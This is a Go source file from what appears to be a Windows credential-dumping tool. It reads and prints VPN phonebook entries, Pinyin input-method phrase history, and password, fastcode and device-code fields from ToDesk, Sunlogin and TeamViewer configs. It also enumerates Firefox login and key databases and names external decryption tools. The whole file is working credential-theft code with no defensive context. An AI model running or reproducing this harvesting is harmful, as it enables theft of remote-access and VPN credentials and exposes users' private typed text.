package main

import (
	"bufio"
	"fmt"
	"os"
	"path/filepath"
	"strings"
)

// ========================================================================
// VPN Credentials — rasphone.pbk parsing
// ========================================================================

func printVpnCred() {
	fmt.Println("--- VPN / Dial-Up Credentials ---")

	appData := os.Getenv("APPDATA")
	if appData == "" {
		fmt.Println("  (APPDATA not set)")
		return
	}

	pbkPath := filepath.Join(appData, "Microsoft", "Network", "Connections", "Pbk", "rasphone.pbk")
	if _, err := os.Stat(pbkPath); os.IsNotExist(err) {
		fmt.Println("  (rasphone.pbk not found — no VPN/Dial-up connections configured)")
		return
	}

	entries := parsePbkFile(pbkPath)
	if len(entries) == 0 {
		fmt.Println("  (no VPN connection entries found)")
		return
	}

	fmt.Printf("  Found %d VPN configuration(s):\n", len(entries))
	for name, phone := range entries {
		fmt.Printf("    Name: %s\n", name)
		fmt.Printf("    Host/Phone: %s\n", phone)
		fmt.Println()
	}
	fmt.Printf("  Config file: %s\n", pbkPath)
	fmt.Println("  To decrypt passwords, use: Dialupass.exe /stext pass.txt")
}

func parsePbkFile(path string) map[string]string {
	entries := make(map[string]string)
	f, err := os.Open(path)
	if err != nil {
		return entries
	}
	defer f.Close()

	var currentEntry string
	scanner := bufio.NewScanner(f)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if strings.HasPrefix(line, "[") && strings.HasSuffix(line, "]") {
			currentEntry = line[1 : len(line)-1]
			entries[currentEntry] = ""
		} else if currentEntry != "" && strings.HasPrefix(line, "PhoneNumber=") {
			phone := strings.TrimPrefix(line, "PhoneNumber=")
			entries[currentEntry] = phone
		}
	}
	for k, v := range entries {
		if v == "" {
			delete(entries, k)
		}
	}
	return entries
}

// ========================================================================
// Chinese Pinyin Input Method — user typed data
// ========================================================================

func printChinesePinyinCred() {
	fmt.Println("--- Microsoft Chinese Pinyin Input Method ---")

	appData := os.Getenv("APPDATA")
	if appData == "" {
		fmt.Println("  (APPDATA not set)")
		return
	}

	chsPath := filepath.Join(appData, "Microsoft", "InputMethod", "Chs")
	if _, err := os.Stat(chsPath); os.IsNotExist(err) {
		fmt.Println("  (Chinese Pinyin IME data directory not found)")
		return
	}

	filesToCheck := []string{
		"ChsPinyinUDL.dat",
		"ChsPinyinIH.dat",
		"ChsPinyinSH.dat",
		"ChsPinyinCL.dat",
	}

	found := false
	for _, fname := range filesToCheck {
		fpath := filepath.Join(chsPath, fname)
		if info, err := os.Stat(fpath); err == nil {
			fmt.Printf("  [+] %s (%d bytes)\n", fname, info.Size())
			found = true
		}
	}
	if !found {
		fmt.Println("  (no Pinyin IME data files found)")
		return
	}

	// Dump UDL file content
	udlPath := filepath.Join(chsPath, "ChsPinyinUDL.dat")
	if data, err := os.ReadFile(udlPath); err == nil {
		readable := extractReadableStrings(data, 4)
		if len(readable) > 0 {
			maxShow := 20
			if len(readable) < maxShow {
				maxShow = len(readable)
			}
			fmt.Printf("\n  User-defined phrases (showing %d of %d):\n", maxShow, len(readable))
			for i := 0; i < maxShow; i++ {
				fmt.Printf("    %s\n", readable[i])
			}
			if len(readable) > maxShow {
				fmt.Printf("    (... %d more)\n", len(readable)-maxShow)
			}
		}
	}

	// Dump SH file content
	shPath := filepath.Join(chsPath, "ChsPinyinSH.dat")
	if data, err := os.ReadFile(shPath); err == nil {
		readable := extractReadableStrings(data, 4)
		if len(readable) > 0 {
			maxShow := 20
			if len(readable) < maxShow {
				maxShow = len(readable)
			}
			fmt.Printf("\n  Self-learning phrases (showing %d of %d):\n", maxShow, len(readable))
			for i := 0; i < maxShow; i++ {
				fmt.Printf("    %s\n", readable[i])
			}
			if len(readable) > maxShow {
				fmt.Printf("    (... %d more)\n", len(readable)-maxShow)
			}
		}
	}
}

func extractReadableStrings(data []byte, minLen int) []string {
	var result []string
	var current []byte
	for _, b := range data {
		if b >= 0x20 && b <= 0x7E || b >= 0x80 {
			current = append(current, b)
		} else {
			if len(current) >= minLen {
				s := strings.TrimSpace(string(current))
				if s != "" {
					result = append(result, s)
				}
			}
			current = nil
		}
	}
	if len(current) >= minLen {
		s := strings.TrimSpace(string(current))
		if s != "" {
			result = append(result, s)
		}
	}
	return result
}

// ========================================================================
// ToDesk credentials — config file + process detection
// ========================================================================

func printToDeskCred() {
	fmt.Println("--- ToDesk ---")

	// Check config
	programFiles := os.Getenv("ProgramFiles")
	if programFiles != "" {
		configPath := filepath.Join(programFiles, "ToDesk", "config.ini")
		if data, err := os.ReadFile(configPath); err == nil {
			fmt.Printf("  Config: %s\n", configPath)
			for _, line := range strings.Split(string(data), "\n") {
				line = strings.TrimSpace(line)
				if strings.Contains(line, "=") {
					fmt.Printf("    %s\n", line)
				}
			}
		}
	}

	// Alternative config location
	localAppData := os.Getenv("LOCALAPPDATA")
	if localAppData != "" {
		altConfig := filepath.Join(localAppData, "ToDesk", "config.ini")
		if data, err := os.ReadFile(altConfig); err == nil {
			fmt.Printf("  Config (user): %s\n", altConfig)
			for _, line := range strings.Split(string(data), "\n") {
				line = strings.TrimSpace(line)
				if strings.Contains(line, "=") {
					fmt.Printf("    %s\n", line)
				}
			}
		}
	}

	// Check process
	pid := findProcessPID("ToDesk.exe")
	if pid != 0 {
		fmt.Printf("  Process: ToDesk.exe (PID: %d) Running\n", pid)
	} else {
		fmt.Println("  Process: ToDesk.exe Not Running")
	}
}

// ========================================================================
// SunLogin (SunloginClient / 向日葵) credentials
// ========================================================================

func printSunLoginCred() {
	fmt.Println("--- Sunlogin (SunloginClient / 向日葵) ---")

	localAppData := os.Getenv("LOCALAPPDATA")
	if localAppData != "" {
		configPaths := []string{
			filepath.Join(localAppData, "Oray", "Sunlogin", "config.ini"),
			filepath.Join(localAppData, "Sunlogin", "config.ini"),
			filepath.Join(localAppData, "Oray", "SunloginClient", "config.ini"),
		}
		for _, cp := range configPaths {
			if data, err := os.ReadFile(cp); err == nil {
				fmt.Printf("  Config: %s\n", cp)
				for _, line := range strings.Split(string(data), "\n") {
					line = strings.TrimSpace(line)
					if strings.HasPrefix(line, "password=") || strings.HasPrefix(line, "fastcode=") ||
						strings.HasPrefix(line, "encry_pwd=") || strings.HasPrefix(line, "pwd=") ||
						strings.HasPrefix(line, "device_code=") || strings.HasPrefix(line, "mobile=") ||
						strings.HasPrefix(line, "email=") {
						fmt.Printf("    %s\n", line)
					}
				}
				break
			}
		}
	}

	pid := findProcessPID("SunloginClient.exe")
	if pid != 0 {
		fmt.Printf("  Process: SunloginClient.exe (PID: %d) Running\n", pid)
	} else {
		fmt.Println("  Process: SunloginClient.exe Not Running")
	}
}

// ========================================================================
// TeamViewer credentials — config file + process detection
// ========================================================================

func printTeamViewerCred() {
	fmt.Println("--- TeamViewer ---")

	// Try multiple possible locations
	searchPaths := []string{
		filepath.Join(os.Getenv("ProgramFiles"), "TeamViewer", "TeamViewer.ini"),
		filepath.Join(os.Getenv("ProgramFiles(x86)"), "TeamViewer", "TeamViewer.ini"),
		filepath.Join(os.Getenv("WinDir"), "TeamViewer", "TeamViewer.ini"),
	}

	// Also check ProgramData
	programData := os.Getenv("ProgramData")
	if programData != "" {
		searchPaths = append(searchPaths,
			filepath.Join(programData, "TeamViewer", "TeamViewer.ini"))
	}

	found := false
	for _, cp := range searchPaths {
		if data, err := os.ReadFile(cp); err == nil {
			fmt.Printf("  Config: %s\n", cp)
			for _, line := range strings.Split(string(data), "\n") {
				line = strings.TrimSpace(line)
				if strings.HasPrefix(line, "Password") || strings.HasPrefix(line, "ServerPassword") ||
					strings.HasPrefix(line, "SecurityPassword") || strings.HasPrefix(line, "ClientID") ||
					strings.HasPrefix(line, "License") || strings.HasPrefix(line, "Proxy") {
					parts := strings.SplitN(line, "=", 2)
					if len(parts) == 2 {
						fmt.Printf("    %s = %s\n", parts[0], parts[1])
					}
				}
			}
			found = true
			break
		}
	}
	if !found {
		fmt.Println("  (TeamViewer config not found)")
	}

	pid := findProcessPID("TeamViewer.exe")
	if pid != 0 {
		fmt.Printf("  Process: TeamViewer.exe (PID: %d) Running\n", pid)
	} else {
		fmt.Println("  Process: TeamViewer.exe Not Running")
	}
}

// ========================================================================
// Firefox credentials — profile enumeration
// ========================================================================

func printFirefoxCred() {
	fmt.Println("--- Firefox ---")

	appData := os.Getenv("APPDATA")
	if appData == "" {
		fmt.Println("  (APPDATA not set)")
		return
	}

	profilesPath := filepath.Join(appData, "Mozilla", "Firefox", "Profiles")
	entries, err := os.ReadDir(profilesPath)
	if err != nil {
		fmt.Println("  (Firefox profiles not found)")
		return
	}

	hasData := false
	for _, entry := range entries {
		if !entry.IsDir() {
			continue
		}
		profileDir := filepath.Join(profilesPath, entry.Name())
		fmt.Printf("\n  Profile: %s\n", entry.Name())

		loginsPath := filepath.Join(profileDir, "logins.json")
		if info, fiErr := os.Stat(loginsPath); fiErr == nil {
			fmt.Printf("    logins.json: %d bytes\n", info.Size())
			hasData = true
		}
		keyDB := filepath.Join(profileDir, "key4.db")
		if info, fiErr := os.Stat(keyDB); fiErr == nil {
			fmt.Printf("    key4.db: %d bytes\n", info.Size())
			hasData = true
		}
		certDB := filepath.Join(profileDir, "cert9.db")
		if info, fiErr := os.Stat(certDB); fiErr == nil {
			fmt.Printf("    cert9.db: %d bytes\n", info.Size())
			hasData = true
		}

		// List JSON data files
		profileFiles, _ := os.ReadDir(profileDir)
		for _, f := range profileFiles {
			name := f.Name()
			if strings.HasSuffix(name, ".json") && !f.IsDir() {
				if info, fiErr := f.Info(); fiErr == nil {
					fmt.Printf("    [data] %s (%d bytes)\n", name, info.Size())
				}
			}
		}
	}

	if !hasData {
		fmt.Println("  (no saved login data found in Firefox profiles)")
	}

	fmt.Println("\n  [!] Full Firefox credential decryption requires NSS crypto")
	fmt.Println("      (ASN.1 + SHA-256 PBE + 3DES) not yet implemented.")
	fmt.Println("      Use firefox_decrypt.py on copied logins.json + key4.db")
}
